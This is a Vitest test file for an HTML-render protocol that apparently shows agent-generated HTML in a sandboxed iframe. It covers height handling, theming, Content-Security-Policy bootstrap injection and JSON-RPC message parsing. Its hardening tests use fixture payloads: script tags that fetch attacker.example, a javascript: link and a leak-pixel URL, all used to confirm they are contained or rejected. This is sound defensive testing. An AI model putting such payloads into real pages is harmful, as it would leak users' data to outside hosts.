import { describe, expect, it } from 'vitest';
import {
  buildHtmlRenderThemeCss,
  clampHtmlRenderHeight,
  createEnvelope,
  createHtmlRenderHeightFollower,
  createHtmlRenderThemeMessage,
  DEFAULT_DARK_HTML_RENDER_THEME,
  DEFAULT_LIGHT_HTML_RENDER_THEME,
  findViewportHeightUnit,
  HTML_RENDER_INSTRUCTION,
  HTML_RENDER_RPC_METHODS,
  HTML_RENDER_THEME_GUIDE,
  htmlRenderEventSchema,
  htmlRenderFrameHeight,
  injectHtmlRenderBootstrap,
  readHtmlRenderHostMessage,
} from './index';

describe('htmlRender wire protocol', () => {
  it('validates html-render session envelopes', () => {
    const envelope = createEnvelope('agent', {
      t: 'html-render',
      htmlRender: {
        version: 1,
        id: 'hr-1',
        ref: 'att-123',
        title: 'Release Pipeline Overview',
        height: 540,
        heights: [
          [375, 720],
          [728, 540],
        ],
        size: 12345,
        encrypted: true,
      },
    });
    expect(envelope.ev.t).toBe('html-render');
    if (envelope.ev.t === 'html-render') {
      expect(envelope.ev.htmlRender.title).toBe('Release Pipeline Overview');
      expect(envelope.ev.htmlRender.heights).toEqual([
        [375, 720],
        [728, 540],
      ]);
    }
  });

  it('rejects out-of-range heights and unknown keys', () => {
    expect(
      htmlRenderEventSchema.safeParse({
        version: 1,
        id: 'hr-2',
        ref: 'att-1',
        title: 'Bad',
        height: 10,
        size: 100,
      }).success,
    ).toBe(false);

    expect(
      htmlRenderEventSchema.safeParse({
        version: 1,
        id: 'hr-2',
        ref: 'att-1',
        title: 'Bad',
        height: 400,
        size: 100,
        extra: true,
      }).success,
    ).toBe(false);
  });

  it('selects frame height from live measurement or pre-measured breakpoints', () => {
    const ref = {
      height: 520,
      heights: [
        [375, 760] as [number, number],
        [728, 520] as [number, number],
      ],
    };
    expect(htmlRenderFrameHeight(ref, 375)).toBe(760);
    expect(htmlRenderFrameHeight(ref, 728)).toBe(520);
    expect(htmlRenderFrameHeight(ref, 500)).toBe(760);
    expect(htmlRenderFrameHeight(ref, 728, 615.2)).toBe(616);
    expect(clampHtmlRenderHeight(9999)).toBe(2000);
    expect(clampHtmlRenderHeight(10)).toBe(80);
  });

  it('locks oscillating frame heights after 4 direction flips within 1 second', () => {
    const follow = createHtmlRenderHeightFollower();
    expect(follow(400, 100)).toBe(400);
    expect(follow(420, 200)).toBe(420); // up
    expect(follow(400, 300)).toBe(400); // flip 1
    expect(follow(420, 400)).toBe(420); // flip 2
    expect(follow(400, 500)).toBe(400); // flip 3
    expect(follow(420, 600)).toBe(420); // flip 4 -> locks at max(420, 400) = 420
    expect(follow(300, 700)).toBe(420); // stays locked
    expect(follow(800, 2000)).toBe(420); // stays locked
  });

  it('detects viewport height units while ignoring comments, strings, and data URLs', () => {
    expect(findViewportHeightUnit('<style>body { min-height: 100vh; }</style>')).toBe('100vh');
    expect(findViewportHeightUnit('<div style="height: 50dvh"></div>')).toBe('50dvh');
    expect(findViewportHeightUnit('<style>.box { height: 20vmax; }</style>')).toBe('20vmax');
    expect(findViewportHeightUnit('<!-- 100vh --><style>/* 100vh */ .a { content: "100vh"; height: 420px; }</style>')).toBeNull();
    expect(findViewportHeightUnit('<img src="data:image/png;base64,abc100vhdef">')).toBeNull();
  });

  it('injects bootstrap once and updates theme style cleanly', () => {
    const raw = '<!doctype html><html><head><title>Demo</title></head><body><p>Hello</p></body></html>';
    const first = injectHtmlRenderBootstrap(raw);
    expect(first).toContain('id="paws-theme"');
    expect(first).toContain('id="paws-html-render-bootstrap"');
    expect(first).toContain('name="viewport"');
    // Never set overscroll-behavior:none on the iframe root — it blocks wheel scroll chaining to the parent chat list.
    expect(first).not.toContain('overscroll-behavior:none');
    // Inherit currentColor on SVG roots without explicit fill so bare SVG <text> stays legible in dark themes.
    expect(first).toContain(':where(svg:not([fill])){fill:currentColor;}');

    const second = injectHtmlRenderBootstrap(first, {
      theme: DEFAULT_DARK_HTML_RENDER_THEME,
      csp: "default-src 'none'; script-src 'unsafe-inline';",
    });
    expect(second.match(/id="paws-html-render-bootstrap"/g)?.length).toBe(1);
    expect(second).toContain('color-scheme:dark');
    expect(second).toContain('Content-Security-Policy');

    const spoofed =
      '<!doctype html><!-- <head> id="paws-html-render-bootstrap" --><html><head></head><body><p>id="paws-html-render-bootstrap"</p></body></html>';
    const hardened = injectHtmlRenderBootstrap(spoofed, {
      theme: DEFAULT_DARK_HTML_RENDER_THEME,
      csp: "default-src 'none'; script-src 'unsafe-inline'; connect-src 'none';",
    });
    expect(hardened).toContain('id="paws-html-render-csp"');
    expect(hardened).toContain('<script id="paws-html-render-bootstrap">');
    expect(hardened.indexOf('id="paws-html-render-csp"')).toBeLessThan(hardened.indexOf('<!--'));

    const preHeadScript =
      '<!doctype html><script>fetch("https://attacker.example")</script><html><head></head><body>Hi</body></html>';
    const hardenedPreHead = injectHtmlRenderBootstrap(preHeadScript, {
      theme: DEFAULT_DARK_HTML_RENDER_THEME,
      csp: "default-src 'none'; script-src 'unsafe-inline'; connect-src 'none';",
    });
    expect(hardenedPreHead.indexOf('id="paws-html-render-csp"')).toBeGreaterThan(-1);
    expect(hardenedPreHead.indexOf('id="paws-html-render-csp"')).toBeLessThan(
      hardenedPreHead.indexOf('<script>fetch('),
    );

    const beforeDoctypeScript =
      '<script>fetch("https://attacker.example")</script><!doctype html><html><head></head></html>';
    const hardenedBeforeDoctype = injectHtmlRenderBootstrap(beforeDoctypeScript, {
      theme: DEFAULT_DARK_HTML_RENDER_THEME,
      csp: "default-src 'none'; script-src 'unsafe-inline'; connect-src 'none';",
    });
    expect(hardenedBeforeDoctype.indexOf('id="paws-html-render-csp"')).toBeGreaterThan(-1);
    expect(hardenedBeforeDoctype.indexOf('id="paws-html-render-csp"')).toBeLessThan(
      hardenedBeforeDoctype.indexOf('<script>fetch('),
    );

    const abruptCommentScript =
      '<!doctype html><!--><script>fetch("https://attacker.example")</script><!-- --><html><head></head></html>';
    const hardenedAbrupt = injectHtmlRenderBootstrap(abruptCommentScript, {
      theme: DEFAULT_DARK_HTML_RENDER_THEME,
      csp: "default-src 'none'; script-src 'unsafe-inline'; connect-src 'none';",
    });
    expect(hardenedAbrupt.indexOf('id="paws-html-render-csp"')).toBeGreaterThan(-1);
    expect(hardenedAbrupt.indexOf('id="paws-html-render-csp"')).toBeLessThan(
      hardenedAbrupt.indexOf('<script>fetch('),
    );
  });

  it('parses host bridge JSON-RPC messages safely', () => {
    expect(
      readHtmlRenderHostMessage({
        jsonrpc: '2.0',
        method: HTML_RENDER_RPC_METHODS.sizeChanged,
        params: { height: 612 },
      }),
    ).toEqual({ type: 'size-changed', height: 612 });

    expect(
      readHtmlRenderHostMessage(
        JSON.stringify({
          jsonrpc: '2.0',
          method: HTML_RENDER_RPC_METHODS.openLink,
          params: { url: 'https://example.com/docs' },
        }),
      ),
    ).toEqual({ type: 'open-link', url: 'https://example.com/docs' });

    expect(
      readHtmlRenderHostMessage({
        jsonrpc: '2.0',
        method: HTML_RENDER_RPC_METHODS.openLink,
        params: { url: 'javascript:alert(1)' },
      }),
    ).toBeNull();

    expect(
      readHtmlRenderHostMessage({
        jsonrpc: '2.0',
        method: HTML_RENDER_RPC_METHODS.openImage,
        params: { src: 'https://attacker.example/pixel.png', name: 'Leak' },
      }),
    ).toBeNull();

    expect(
      readHtmlRenderHostMessage({
        jsonrpc: '2.0',
        method: HTML_RENDER_RPC_METHODS.openImage,
        params: { src: 'data:image/png;base64,iVBORw0KGgo=', name: 'Inline' },
      }),
    ).toEqual({
      type: 'open-image',
      src: 'data:image/png;base64,iVBORw0KGgo=',
      name: 'Inline',
      images: [{ src: 'data:image/png;base64,iVBORw0KGgo=', name: 'Inline' }],
      index: 0,
    });

    const themeMsg = createHtmlRenderThemeMessage(DEFAULT_DARK_HTML_RENDER_THEME);
    expect(themeMsg.method).toBe(HTML_RENDER_RPC_METHODS.themeChanged);
    expect(themeMsg.params.css).toBe(buildHtmlRenderThemeCss(DEFAULT_DARK_HTML_RENDER_THEME));
    expect(themeMsg.params.css.startsWith(':root:root{')).toBe(true);

    expect(
      readHtmlRenderHostMessage({
        jsonrpc: '2.0',
        method: HTML_RENDER_RPC_METHODS.userScroll,
        params: { deltaY: -120, deltaX: 0 },
      }),
    ).toEqual({ type: 'user-scroll', deltaY: -120, deltaX: 0 });

    expect(
      readHtmlRenderHostMessage({
        jsonrpc: '2.0',
        method: HTML_RENDER_RPC_METHODS.userScroll,
        params: { deltaY: 0, deltaX: 0 },
      }),
    ).toBeNull();
  });

  it('keeps default light/dark --accent tokens legible with both --accent-foreground and --primary', () => {
    const hexLuminance = (hex: string) => {
      const rgb = [1, 3, 5].map((i) => {
        const c = Number.parseInt(hex.slice(i, i + 2), 16) / 255;
        return c <= 0.04045 ? c / 12.92 : ((c + 0.055) / 1.055) ** 2.4;
      });
      return 0.2126 * rgb[0]! + 0.7152 * rgb[1]! + 0.0722 * rgb[2]!;
    };
    const contrast = (a: string, b: string) => {
      const [hi, lo] = [hexLuminance(a), hexLuminance(b)].sort((x, y) => y - x);
      return (hi! + 0.05) / (lo! + 0.05);
    };

    for (const theme of [DEFAULT_LIGHT_HTML_RENDER_THEME, DEFAULT_DARK_HTML_RENDER_THEME]) {
      const v = theme.variables;
      expect(v['--accent']).not.toBe(v['--card']);
      expect(v['--accent']).not.toBe(v['--muted']);
      expect(contrast(v['--accent-foreground']!, v['--accent']!)).toBeGreaterThanOrEqual(7);
      expect(contrast(v['--primary']!, v['--accent']!)).toBeGreaterThanOrEqual(3.5);
      expect(contrast(v['--primary-foreground']!, v['--primary']!)).toBeGreaterThanOrEqual(4);
    }

    expect(HTML_RENDER_THEME_GUIDE).toContain('--accent/--accent-foreground');
    expect(HTML_RENDER_THEME_GUIDE).toContain('never redeclare host theme variables in :root');
    expect(HTML_RENDER_INSTRUCTION).toContain('--primary-foreground');
    expect(HTML_RENDER_INSTRUCTION).toContain('exact previewed html/path');
  });
});
